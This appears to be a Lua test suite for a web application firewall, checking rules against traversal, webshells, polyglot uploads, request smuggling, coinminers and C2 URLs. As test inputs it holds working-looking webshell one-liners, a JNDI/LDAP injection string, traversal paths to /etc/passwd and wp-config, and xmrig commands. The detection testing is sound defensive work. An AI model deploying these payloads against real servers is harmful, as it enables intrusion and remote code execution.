-- ── Test 43: W3 ext — hex2bin contributes to obfuscation score (rule 405) ───
do
  disable_all_rules()
  waf.set_rule("rule_script_obfuscation", "challenge")

  -- hex2bin (+2) + base64_decode (+2) + eval (+3) = 7 → past min_score (6).
  local hit, reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "x=eval(hex2bin(base64_decode($_POST['p'])))",
  }))
  check(hit == true,                                         "43: W3 ext — hit")
  check(reason and reason:find("HEX2BIN", 1, true),          "43: W3 ext — HEX2BIN in tags")
  check(rule_id == 405,                                      "43: W3 ext — rule id 405")
end

-- ── Test 44: B2 ext — TRACE method emits sub-tag in reason ──────────────────
do
  disable_all_rules()
  waf.set_rule("rule_exploit_methods", "block")

  local hit, reason, _ttl, action = waf.check(fresh_ctx({ method = "TRACE" }))
  check(hit == true,                              "44: B2 ext — TRACE hit")
  check(reason == "WAF_EXPLOIT_METHOD:TRACE",     "44: B2 ext — sub-tag emitted")
  check(action == "block",                        "44: B2 ext — block action preserved")
end

-- ── Test 45: PROPFIND/SEARCH no longer trigger rule_exploit_methods ─────────
-- DAV methods are used by ownCloud/Nextcloud/Outlook; flagging them globally
-- breaks login/sync. They must pass through even when the rule is set to block.
do
  disable_all_rules()
  waf.set_rule("rule_exploit_methods", "block")

  local hit_p = waf.check(fresh_ctx({ method = "PROPFIND" }))
  check(hit_p ~= true, "45: PROPFIND not flagged by rule_exploit_methods")

  local hit_s = waf.check(fresh_ctx({ method = "SEARCH" }))
  check(hit_s ~= true, "45: SEARCH not flagged by rule_exploit_methods")
end

-- ── Test 46: X2-stratum ext — stratum+tcp:// fires rule 701 ─────────────────
do
  disable_all_rules()
  waf.set_rule("rule_ssrf", "logonly")

  local hit, reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    args = "url=stratum+tcp://pool.minexmr.com:4444",
  }))
  check(hit == true,                          "46: X2-stratum — hit")
  check(reason == "WAF_SSRF:SSRF_STRATUM",    "46: X2-stratum — reason")
  check(rule_id == 701,                       "46: X2-stratum — rule id 701 (folded, not new)")
end

-- ── Test 47: X1 c2_tunnel — pastebin raw URL in body (rule 702) ──────────────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "fetch=https://pastebin.com/raw/AbCdEf12",
  }))
  check(hit == true,                          "47: X1 c2_tunnel — hit")
  check(reason == "WAF_C2:TUNNEL:PASTEBIN_RAW", "47: X1 c2_tunnel — reason")
  check(action == "logonly",                  "47: X1 c2_tunnel — logonly")
  check(rule_id == 702,                       "47: X1 c2_tunnel — rule id 702")
end

-- ── Test 48: X1 c2_tunnel — Discord CDN attachment URL ──────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    args = "url=https://cdn.discordapp.com/attachments/123/456/payload.exe",
  }))
  check(hit == true,                                       "48: X1 c2_tunnel — discord hit")
  check(reason == "WAF_C2:TUNNEL:DISCORD_CDN",             "48: X1 c2_tunnel — discord tag")
end

-- ── Test 49: X1 c2_tunnel — bare pastebin.com without /raw/ doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  -- Pastebin homepage URLs don't have /raw/ — those are usually shared by
  -- humans, not used for C2.
  local hit = waf.check(fresh_ctx({
    args = "ref=https://pastebin.com/AbCdEf12",
  }))
  check(hit == false, "49: X1 c2_tunnel — bare pastebin.com without /raw/, no hit")
end

-- ── Test 50: X2 coinminer — xmrig invocation flag (rule 327) ────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "cmd=xmrig --url stratum+tcp://pool.example:4444 -u WALLET",
  }))
  check(hit == true,                                          "50: X2 coinminer — hit")
  check(reason and reason:find("COINMINER:XMRIG_URL", 1, true), "50: X2 coinminer — XMRIG_URL tag")
  check(action == "logonly",                                  "50: X2 coinminer — logonly")
  check(rule_id == 327,                                       "50: X2 coinminer — rule id 327")
end

-- ── Test 51: X2 coinminer — public pool hostname only ───────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    body = "config=pool.minexmr.com:5555",
  }))
  check(hit == true,                                                "51: X2 coinminer — pool hit")
  check(reason and reason:find("COINMINER:POOL_MINEXMR", 1, true),  "51: X2 coinminer — POOL_MINEXMR tag")
end

-- ── Test 52: B1 smuggling_cl — both Content-Length and Transfer-Encoding ────
do
  disable_all_rules()
  waf.set_rule("rule_smuggling_cl", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = {
      ["Content-Length"]    = "10",
      ["Transfer-Encoding"] = "chunked",
    },
    body = "abcdef",
  }))
  check(hit == true,                              "52: B1 smuggling_cl — hit")
  check(reason == "WAF_HTTP_SMUGGLING:CL_AND_TE", "52: B1 smuggling_cl — CL_AND_TE tag")
  check(action == "logonly",                      "52: B1 smuggling_cl — logonly")
  check(rule_id == 608,                           "52: B1 smuggling_cl — rule id 608")
end

-- ── Test 53: B1 smuggling_cl — multi-CL (joined by nginx) ───────────────────
do
  disable_all_rules()
  waf.set_rule("rule_smuggling_cl", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Length"] = "5, 10" },
    body    = "abc",
  }))
  check(hit == true,                              "53: B1 smuggling_cl — multi-CL hit")
  check(reason == "WAF_HTTP_SMUGGLING:MULTI_CL",  "53: B1 smuggling_cl — MULTI_CL tag")
end

-- ── Test 54: B1 smuggling_cl — well-formed CL alone doesn't fire ────────────
do
  disable_all_rules()
  waf.set_rule("rule_smuggling_cl", "logonly")

  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Length"] = "12" },
    body    = "Hello world!",
  }))
  check(hit == false, "54: B1 smuggling_cl — well-formed CL, no hit")
end

-- ── Test 54z: ctx.self_origin short-circuits the WAF before any rule runs ──
-- cfm.lua computes self_origin via is_self_origin(ip) and passes it into
-- waf.check(). Even with rules that would otherwise fire on a payload,
-- self-origin must return (false, nil, nil, nil) immediately — defence in
-- depth against any caller that bypasses cfm.lua's Step 0a hard bypass.
do
  disable_all_rules()
  -- Block-class rule that would normally fire on a JNDI payload.
  waf.set_rule("rule_rce", "block")

  local hit, reason, ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = true,
  }))
  check(hit == false,   "54z: self_origin — hit=false despite RCE payload")
  check(reason == nil,  "54z: self_origin — reason nil")
  check(ttl == nil,     "54z: self_origin — ttl nil")
  check(action == nil,  "54z: self_origin — action nil")
end

-- ── Test 54z2: ctx.self_origin=false does not bypass ─────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")

  local hit, _reason, _ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = false,
  }))
  check(hit == true,        "54z2: self_origin=false — RCE still fires")
  check(action == "block",  "54z2: self_origin=false — action=block")
end

-- ── Test 54a: detect_traversal — signal-based matching (rule 101) ───────────
-- The detector fires only on strong-signal traversal:
--   * null bytes (raw or percent-encoded)
--   * encoded `..%2f` / `%2e%2e/` variants
--   * multi-hop `../../`
--   * single `../` paired with a sensitive sink (wp-config, /etc/passwd,
--     pearcmd, xmlrpc.php, etc.)
-- Single `../` against benign targets (phpThumb `?src=../images/foo.jpg`)
-- and three-or-more-dot patterns (FB share-debug `/.../x`, ellipsis CMS
-- slugs `/pro.../x/`) must NOT fire. Mirrors the 2026-05-05 → 2026-05-11
-- mars/virgo/orion log sample.
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "challenge")

  local cases = {
    -- True positives — every shape we observed in real attacks
    { uri = "/contrib/acog/print_form.php",
      args = "formname=../../../etc/passwd%00",
      expect = true,  label = "TP: null byte + etc/passwd" },
    { uri = "/wp-admin/admin-ajax.php",
      args = "template=../xmlrpc.php&value=a",
      expect = true,  label = "TP: ../ + xmlrpc.php sink" },
    { uri = "/wp-admin/admin-ajax.php",
      args = "template=../../../../../../../wp-config&value=a",
      expect = true,  label = "TP: multi-hop + wp-config" },
    { uri = "/wp-admin/admin-ajax.php",
      args = "template=..%2F..%2F..%2F..%2F..%2F..%2Fwp-config",
      expect = true,  label = "TP: encoded ..%2F variant" },
    { uri = "/wp-admin/admin-ajax.php",
      args = "action=revslider_show_image&img=../wp-config.php",
      expect = true,  label = "TP: RevSlider wp-config LFI" },
    { uri = "/index.php",
      args = "lang=../../../../../../../../usr/local/lib/php/pearcmd",
      expect = true,  label = "TP: pearcmd RCE" },

    -- False positives — must NOT fire
    { uri = "/.../eyritania-roska-pantavrexi",
      args = "",
      expect = false, label = "FP: FB share-debug /.../" },
    { uri = "/pro.../blouzaki-t-shirt-craft/",
      args = "",
      expect = false, label = "FP: CMS ellipsis slug /pro.../" },
    { uri = "/product.../papoutsia-ergasias/",
      args = "",
      expect = false, label = "FP: CMS ellipsis slug /product.../" },
    { uri = "/mparmp.../mparmpastathis-horeca.html",
      args = "",
      expect = false, label = "FP: CMS ellipsis slug /mparmp.../" },
    { uri = "/.../papoutsi-ergasias-rodi.../",
      args = "",
      expect = false, label = "FP: trailing triple-dot /x.../"  },
    { uri = "/thumb/phpThumb.php",
      args = "src=../images/products/1455634838_Photo-0445.jpg&w=800&h=600",
      expect = false, label = "FP: phpThumb single ../ to benign /images/" },
  }

  for _, c in ipairs(cases) do
    local hit = waf.check(fresh_ctx({ uri = c.uri, args = c.args }))
    check(hit == c.expect,
      string.format("54a: detect_traversal — %s (uri=%s)", c.label, c.uri))
  end
end

-- ── Test 55: B3 long_path_segment — segment ≥ 800 chars (rule 102) ──────────
do
  disable_all_rules()
  waf.set_rule("rule_long_path_segment", "logonly")

  -- 900-byte segment, well over the 800-byte threshold.
  local big = string.rep("A", 900)
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    uri = "/api/" .. big,
  }))
  check(hit == true,                                  "55: B3 long_path_segment — hit")
  check(reason == "WAF_LONG_PATH:SEG_900",            "55: B3 long_path_segment — SEG_900 tag")
  check(action == "logonly",                          "55: B3 long_path_segment — logonly")
  check(rule_id == 102,                               "55: B3 long_path_segment — rule id 102")
end

-- ── Test 56: B3 long_path_segment — short URI doesn't fire ──────────────────
do
  disable_all_rules()
  waf.set_rule("rule_long_path_segment", "logonly")

  local hit = waf.check(fresh_ctx({
    uri = "/some/normal/path/with/many/segments/index.html",
  }))
  check(hit == false, "56: B3 long_path_segment — normal URI, no hit")
end

-- ── Test 56b: B3 long_path_segment — UTF-8 Greek slug under threshold ───────
-- Mirrors real news1.gr / nitromag.gr product URLs that were producing
-- SEG_319 / SEG_603 false positives at the old 256 threshold. ~700 bytes,
-- single segment, must not fire under the 800-byte threshold.
do
  disable_all_rules()
  waf.set_rule("rule_long_path_segment", "logonly")

  -- 16 × 43 bytes = 688 bytes — bigger than the historical SEG_603 false
  -- positive on news1.gr but still safely under the 800-byte threshold.
  local greek_slug = string.rep("%CE%91%CE%BD%CF%84%CF%81%CE%B9%CE%BA%CE%AC-", 16)
  local hit = waf.check(fresh_ctx({
    uri = "/p/" .. greek_slug .. "/",
  }))
  check(hit == false, "56b: B3 long_path_segment — UTF-8 slug below 800 doesn't fire")
end

-- ── Test 57: B4 header_flood — > 16 KB of non-session headers (rule 609) ────
do
  disable_all_rules()
  waf.set_rule("rule_header_flood", "logonly")

  -- Build a non-session header > 16 KB. X-Custom: <17000 chars>
  local big = string.rep("X", 17000)
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    headers = { ["X-Custom-Junk"] = big },
  }))
  check(hit == true,                                "57: B4 header_flood — hit")
  check(reason and reason:find("WAF_HEADER_FLOOD:FLOOD:", 1, true),
                                                    "57: B4 header_flood — FLOOD tag")
  check(action == "logonly",                        "57: B4 header_flood — logonly")
  check(rule_id == 609,                             "57: B4 header_flood — rule id 609")
end

-- ── Test 58: B4 header_flood — large Cookie alone doesn't fire ──────────────
do
  disable_all_rules()
  waf.set_rule("rule_header_flood", "logonly")

  -- 17 KB Cookie — legit on shared hosting with WP/cPanel session bloat.
  local big = string.rep("c", 17000)
  local hit = waf.check(fresh_ctx({
    headers = { ["Cookie"] = big },
  }))
  check(hit == false, "58: B4 header_flood — Cookie alone is session state, no hit")
end

-- Helper to build a multipart body with a single part of the given headers
-- and payload. Boundary is a fixed test sentinel; the same string is fed
-- into the request Content-Type header.
local TEST_BOUNDARY = "----CFMTestBoundary12345"
local function multipart_body(part_headers, payload)
  return "--" .. TEST_BOUNDARY .. "\r\n"
      .. part_headers .. "\r\n\r\n"
      .. payload .. "\r\n"
      .. "--" .. TEST_BOUNDARY .. "--\r\n"
end
local TEST_CT = "multipart/form-data; boundary=" .. TEST_BOUNDARY

-- ── Test 59: W4 polyglot — image/png CT + <?php opener (rule 412) ───────────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  local body = multipart_body(
    'Content-Disposition: form-data; name="avatar"; filename="x.png"\r\n'
    .. 'Content-Type: image/png',
    "<?php @eval($_POST['c']); ?>")
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == true,                                       "59: W4 polyglot — hit")
  check(reason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP",       "59: W4 polyglot — POLYGLOT_PHP tag")
  check(action == "logonly",                               "59: W4 polyglot — logonly")
  check(rule_id == 412,                                    "59: W4 polyglot — rule id 412")
end

-- ── Test 60: W4 polyglot — .jpg filename without image CT still fires ───────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- No Content-Type on the part — but the filename ends in .jpg, which is
  -- enough to trigger the image-claimed branch.
  local body = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="cute.jpg"',
    "GIF89a<?php system($_GET['c']); ?>")
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == true,                                                    "60: W4 polyglot — .jpg name, no CT, hit")
  check(reason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP",                    "60: W4 polyglot — POLYGLOT_PHP tag")
end

-- ── Test 60b: W4 polyglot — real photos carrying "<%" by chance don't fire ──
-- The first 64 bytes of two real uploads from rigel (2026-11-01): a JPEG whose
-- quantization table holds 0x3C 0x25, and a WebP whose RIFF size does. `<%`
-- is ASP/JSP, which nothing on the fleet executes; ~1 in 1 000 real images
-- carry it, and rule 412 banned customers for their product photos.
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")
  local function unhex(h) return (h:gsub("..", function(x) return string.char(tonumber(x, 16)) end)) end
  local samples = {
    { "photo.jpg", "image/jpeg", "ffd8ffe000104a46494600010100000100010000ffdb0084000b0b0b0b0c0b0d0e0e0d12131113121a181616181a271c1e1c1e1c273c252b25252b253c354034" },
    { "photo.webp", "image/webp", "524946463c2501005745425056503820302501001020069d012a000455053ed164a950a82539b8a6356a53301a09676edc82d51efd0703418f23ed5b890abfc5" },
  }
  for _, sm in ipairs(samples) do
    local bytes = unhex(sm[3])
    check(bytes:find("<%", 1, true) ~= nil, "60b: sample " .. sm[1] .. " carries <%")
    local body = multipart_body(
      'Content-Disposition: form-data; name="async-upload"; filename="' .. sm[1] .. '"\r\n'
      .. 'Content-Type: ' .. sm[2],
      bytes .. string.rep("\0", 256))
    local hit, reason = waf.check(fresh_ctx({
      method  = "POST",
      headers = { ["Content-Type"] = TEST_CT },
      body    = body,
    }))
    check(hit == false, "60b: W4 polyglot — real " .. sm[1] .. " with <% by chance, no hit (got " .. tostring(reason) .. ")")
  end
  -- A stray 3C 3F 3D in an image's binary is not a short echo; a real one is.
  local stray = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.jpg"\r\nContent-Type: image/jpeg',
    "\255\216\255\224\0\16JFIF\0\1<?=\3\200\255\219\0\132" .. string.rep("\0", 64))
  check(waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = stray })) == false,
        "60b: W4 polyglot — stray <?= bytes in a JPEG, no hit")
  local short = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.gif"\r\nContent-Type: image/gif',
    "GIF89a<?=`$_GET[c]`?>")
  local _, sreason = waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = short }))
  check(sreason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP_SHORT", "60b: W4 polyglot — GIF89a<?=`$_GET[c]`?> still fires (got " .. tostring(sreason) .. ")")
  -- An ASP/JSP opener at the very start no longer counts either.
  local body = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.jpg"',
    "<%@ page import=\"java.util.*\" %>")
  check(waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = body })) == false,
        "60b: W4 polyglot — JSP directive no longer counts")
end

-- ── Test 61: W4 polyglot — image part without executable opener doesn't fire ─
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- A real PNG starts with the PNG signature bytes — no <?php / <% / <jsp:.
  local body = multipart_body(
    'Content-Disposition: form-data; name="avatar"; filename="x.png"\r\n'
    .. 'Content-Type: image/png',
    "\x89PNG\r\n\x1a\n....IHDR....actually-an-image")
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == false, "61: W4 polyglot — real PNG bytes, no hit")
end

-- ── Test 62: W4 polyglot — text form field with <?php text doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- A regular text form field (no image CT, no image extension) carrying
  -- <?php text. Rule 402 would scan the raw body and fire; W4 does NOT
  -- because the part isn't image-claimed.
  local body = multipart_body(
    'Content-Disposition: form-data; name="snippet"',
    "<?php echo 'pasted code sample for the article'; ?>")
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == false, "62: W4 polyglot — non-image text field with <?php text, no hit")
end

-- ── Test 63: Rule 404 ext — <?php + $_POST + dynamic include fires (404) ───
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Loader-pattern fingerprint shared by samples 1+4 (forms.php / user.php)
  -- from the 2026-05-09 sample-replay audit: include's argument is a
  -- variable that came from $_POST. Score: <?php(+2) + $_POST(+2) +
  -- dyn-include(+1) = 5 → fires.
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "src=<?php $tmp=$_POST['key']; include $tmp;",
  }))
  check(hit == true,                                          "63: rule 404 ext — hit")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_DYN_INCLUDE",    "63: rule 404 ext — RAW_DYN_INCLUDE tag")
  check(action == "challenge",                                "63: rule 404 ext — challenge action")
  check(rule_id == 404,                                       "63: rule 404 ext — rule id 404 (extension, not new rule)")
end

-- ── Test 64: Rule 404 ext — sanitised forms.php loader (variable include) ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Faithful sanitised excerpt from the 5a71c4ab-forms.php sample:
  -- include_once $_13 (variable form). Score: <?php(+2) + $_POST(+2) +
  -- dyn-include_once(+1) = 5 → fires.
  local body = '<?php if(@$_POST["key"]!==null): '
            .. '$_13="/tmp/.pset"; '
            .. '$f=fopen($_13,"w"); fwrite($f,$payload); fclose($f); '
            .. 'include_once $_13; unlink($_13); '
            .. 'endif;'
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = body,
  }))
  check(hit == true,                                                 "64: rule 404 ext — forms.php sample hit")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_DYN_INCLUDE_ONCE",      "64: rule 404 ext — RAW_DYN_INCLUDE_ONCE tag")
end

-- ── Test 65: Rule 404 ext — bare WP bootstrap (literal include, no SG) ─────
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- WordPress-style bootstrap: literal include __DIR__... — has_dynamic_include
  -- skips this (next char after `include\s+` is `_`, not `$`). Score: 2+0=2.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = '<?php include __DIR__."/wp-blog-header.php";',
  }))
  check(hit == false, "65: rule 404 ext — WP bootstrap (literal include), no hit")
end

-- ── Test 66: Rule 404 ext — legit echo with $_POST does NOT fire (FP fix) ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Pre-fix this body scored 5 (<?php + $_POST + ;<?php bonus) and FP'd
  -- with tag RAW_SUPERGLOBAL — the bonus has been removed. New score:
  -- <?php(+2) + $_POST(+2) = 4 < 5 → no hit. This is the targeted FP fix.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php $x=$_POST['msg']; echo htmlspecialchars($x);",
  }))
  check(hit == false, "66: rule 404 ext — legit echo with $_POST, no FP")
end

-- ── Test 67: Rule 404 ext — legit code-snippet save with literal require ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Code-snippet plugin save: require_once with literal-string path,
  -- alongside a $_POST capture. Pre-fix this scored 5 and FP'd. Now:
  -- has_dynamic_include skips the literal-string require_once, so
  -- score = <?php(+2) + $_POST(+2) = 4 → no hit.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php require_once 'config.php'; $key=$_POST['k']; save($key);",
  }))
  check(hit == false, "67: rule 404 ext — legit literal-require + $_POST, no FP")
end

-- ── Test 67b: Rule 404 — method / static calls are not the exec builtin ────
-- orion 2026-09-28: saving a PDO class in the cPanel File Manager editor was
-- blocked as RAW_EXEC because `$this->db->exec(` matched the global exec().
do
  local function body404(body)
    disable_all_rules()
    waf.set_rule("rule_php_webshell_body", "challenge")
    return waf.check(fresh_ctx({
      method  = "POST",
      headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
      body    = body,
    }))
  end
  local urlenc = function(x)
    return (x:gsub("[^%w%-_%.~]", function(c) return string.format("%%%02X", c:byte()) end))
  end

  -- Negatives: method / nullsafe / static calls and declarations.
  check(body404('<?php $this->db->exec("CREATE TABLE t (id INT)");') == false,
        "67b: ->exec( (PDO) is not RAW_EXEC")
  check(body404("file_charset=utf-8&page=" .. urlenc('<?php $this->db->exec("UPDATE t SET x=1");')) == false,
        "67b: url-encoded editor save with ->exec( is not RAW_EXEC")
  check(body404('<?php $db?->exec("x");') == false, "67b: ?->exec( is not RAW_EXEC")
  check(body404('<?php Runner::system("x");') == false, "67b: ::system( is not RAW_SYSTEM")
  check(body404('<?php $this->assert(true);') == false, "67b: ->assert( is not RAW_ASSERT")
  check(body404('<?php class P { public function exec($q) { return 1; } }') == false,
        "67b: function exec( declaration is not RAW_EXEC")
  check(body404('<?php class P { public function &exec($q) { return $q; } }') == false,
        "67b: function &exec( declaration is not RAW_EXEC")
  check(body404('<?php $r = $a[0]->exec("x"); $s = f()->system("y"); ${"o"}->exec("z");') == false,
        "67b: ]-> )-> }-> are method calls")
  -- PSR-12 fluent chain: whitespace / a newline BEFORE the arrow.
  check(body404("<?php\nclass A { function run() { return $this->db\n    ->exec($sql); } }") == false,
        "67b: multi-line fluent chain ->exec( is not RAW_EXEC")
  check(body404("<?php $pdo\n  ?->exec('x'); $q = $b ->exec('y');") == false,
        "67b: spaced / newline before -> and ?-> are method calls")

  -- Positives: the global builtin still fires, even next to a method call.
  local hit, reason = body404('<?php exec("id");')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: bare exec( still RAW_EXEC")
  hit, reason = body404('<?php @exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: @exec( still RAW_EXEC")
  hit, reason = body404('<?php \\exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: \\exec( still RAW_EXEC")
  hit, reason = body404('<?php $db->exec("x"); exec("id");')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC",
        "67b: a method call earlier does not mask a later global exec(")
  hit, reason = body404('<?php $pdo->exec("x"); system($_GET["c"]);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_SYSTEM_GET",
        "67b: ->exec( plus global system($_GET) still fires")

  -- The exemption is adjacency only: a comment ending in `->` / `::` /
  -- `function` right before a REAL call must not hide it (review finding).
  for _, b in ipairs({
    "<?php //->\nsystem($_GET['c']);",
    "<?php #::\nexec($_POST['c']);",
    "<?php //function\nsystem($_GET['c']);",
    "<?php // $x->\nsystem($_GET['c']);",
    "<?php /* -> */ system($_GET['c']);",
    "<?php $db -> exec ($_GET['c']);",      -- spaced: fails closed
    "<?php $i=0; $i-->system($_GET['c']);", -- `($i--) > system(`: no operand before ->
    "<?php $i-->exec($_POST['c']);",
    "<?php $i?-->system($_GET['c']);",
    "<?php //->system(1);\n system($_GET['c']);",  -- a later real call still scores
  }) do
    check(body404(b) == true, "67b: adjacency-only exemption still fires on " .. b:gsub("\n", "\\n"))
  end
  check(body404("file_charset=utf-8&page=" .. urlenc("<?php //->\nsystem($_GET['c']);")) == true,
        "67b: url-encoded comment steer still fires")

  -- The tag names the call that scored, not a method call with the same name.
  hit, reason = body404('<?php $svc->system($_GET["x"]); exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC",
        "67b: ->system( + $_GET does not tag RAW_SYSTEM_GET when only exec( scored")
end

-- ── Test for regression: rule 402 upload_content path doesn't crash ────────
-- Pre-fix: cfm_waf.lua:679 called is_known_legit_php_upload_endpoint as a
-- bare global (the helper is exported on the util module but no local
-- binding existed in cfm_waf.lua). Any multipart POST that triggered the
-- rule_upload_content branch would crash _M.check with
--   "attempt to call global 'is_known_legit_php_upload_endpoint' (a nil value)"
-- Default mode is `block`, so this fired in production on every multipart
-- upload — but no test exercised the path because of the crash.
do
  disable_all_rules()
  waf.set_rule("rule_upload_content", "block")

  -- Multipart body with a PHP-tag opener — would fire rule 402.
  local body = "--b\r\n"
            .. 'Content-Disposition: form-data; name="f"; filename="x.php"\r\n'
            .. "\r\n"
            .. "<?php eval($_POST['c']);\r\n"
            .. "--b--\r\n"

  -- Non-legit URI: rule should fire.
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/uploads/x.php",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit == true,                                              "regression: rule 402 fires on multipart PHP upload")
  check(reason and reason:find("WAF_UPLOAD_CONTENT", 1, true),    "regression: WAF_UPLOAD_CONTENT family")
  check(action == "block",                                        "regression: block action")
  check(rule_id == 402,                                           "regression: rule id 402")

  -- Legit URI (Code Snippets plugin REST endpoint) should be skipped by
  -- is_known_legit_php_upload_endpoint, so the rule does NOT fire.
  local hit2 = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/wp-json/code-snippets/import",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit2 == false, "regression: rule 402 skipped on Code Snippets endpoint (legit upload bypass)")

  -- String Locator plugin (in-browser PHP file editor) save endpoint — the
  -- POST body is the raw theme/plugin file being edited, so it legitimately
  -- carries <?php. is_known_legit_php_upload_endpoint must skip rule 402 here.
  local hit3 = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/wp-json/string-locator/v1/save",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit3 == false, "regression: rule 402 skipped on String Locator save endpoint (legit code-editor bypass)")
end

-- ── Test 68: Rule 404 ext — eval-family still fires (no regression) ────────
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- The original eval-detection path was the rule's main purpose. Removing
  -- the ;<?php bonus mustn't weaken it. Score: <?php(+2) + $_POST(+2) +
  -- eval((+3) = 7 → fires with RAW_EVAL_POST (the specific lookbehind).
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php @eval($_POST['c']);",
  }))
  check(hit == true,                                              "68: rule 404 ext — eval+$_POST still fires")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_EVAL_POST",          "68: rule 404 ext — RAW_EVAL_POST tag preserved")
end

-- ── Test 69: rule_proxy_header_sqli — duplicate XFF is NOT injection ───────
-- 2026-05 log review FP: Vodafone TR carrier-grade NAT + chained proxies
-- produce duplicate X-Forwarded-For headers; ngx returns those as a table.
-- The old detector flagged any non-string XFF as PROXY_HDR_INJECT and
-- challenged real users browsing normal blog pages. The duplicate-header
-- signal is now dropped; only single-quote SQLi remains.
do
  disable_all_rules()
  waf.set_rule("rule_proxy_header_sqli", "challenge")

  -- Duplicate XFF — ngx-style table value, no quote in either string.
  local hit_dup = waf.check(fresh_ctx({
    headers = { ["X-Forwarded-For"] = { "10.0.0.1", "203.0.113.5" } },
  }))
  check(hit_dup ~= true, "69: duplicate XFF (table value) does NOT trigger PROXY_HDR_INJECT")

